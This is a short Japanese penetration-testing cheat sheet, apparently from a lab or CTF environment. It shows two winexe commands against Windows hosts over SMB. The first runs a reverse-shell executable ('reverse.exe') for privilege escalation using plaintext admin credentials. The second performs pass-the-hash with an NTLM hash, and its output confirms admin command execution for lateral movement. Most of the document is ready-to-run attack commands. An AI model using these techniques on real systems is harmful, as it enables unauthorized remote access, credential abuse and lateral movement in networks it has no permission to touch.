# kaliでWindowsのリモートコマンド実行

## Message

``winexe`` を使用して Windows ホストに対してリモートコマンドを実行する。  
``-U`` で ``ユーザー%パスワード`` を指定し、``//IP`` で対象ホストを指定する。  
最後に実行したいコマンドや実行ファイルパスを指定する。  
SMB（TCP 445）経由でコマンドを実行するため、認証情報と共有アクセスが必要。  
権限昇格検証やリモート実行の確認で使用する。

## Command

```bash batch
winexe -U admin%password123 //10.48.190.217 'C:\privesc\reverse.exe'
```

## Result

```bash stdout

```

## Tag

{none}

# pass-the-hashによるリモートコマンド実行

## Message

ハッシュ値があれば、いちいちレインボーしなくても、そのまま認証に使える。

## Command

```bash batch
winexe -U admin%a9fdfa038c4b75ebc76dc855dd74f0da --pw-nt-hash //10.48.128.183 cmd /c whoami
```

## Result

```bash stdout
win-qba94kb3iof\admin

```

## Tag

win,priv,横展開,lateral,ntlm
